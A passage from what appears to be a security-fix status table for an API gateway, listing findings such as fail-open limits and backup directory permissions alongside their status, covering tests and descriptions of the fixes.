| L6b `LIMITS_FAIL_OPEN` | **Partially fixed** | `test_l6_pause_index_unreadable_fails_closed` | The default stays `true` for quotas and spend. Pause and kill-switch checks now always fail closed: if the pause index cannot be read, the last known set is used, and with none the request gets 503 `service_paused`. A provider-pause check that cannot read the index treats the provider as paused. Spend caps still fail open when KV is down (by design, documented in `.env.example`). |
| L6c backup directory | **Fixed** | `test_l6_backup_dir_is_private` | The default is `<tmp>/gateway-backups-<uid>`, created 0700 and chmod 0700. A symlinked directory is refused. Archives were already written 0600. |
| OpenAPI duplicate operation id for `/cron/purge` | **Fixed** | `test_openapi_operation_ids_unique` | GET is `cron_purge_get` and POST is `cron_purge_post`. |
| Ruff E501 in `routers/alerts.py` | **Fixed** | `ruff check .` | Comment shortened. |
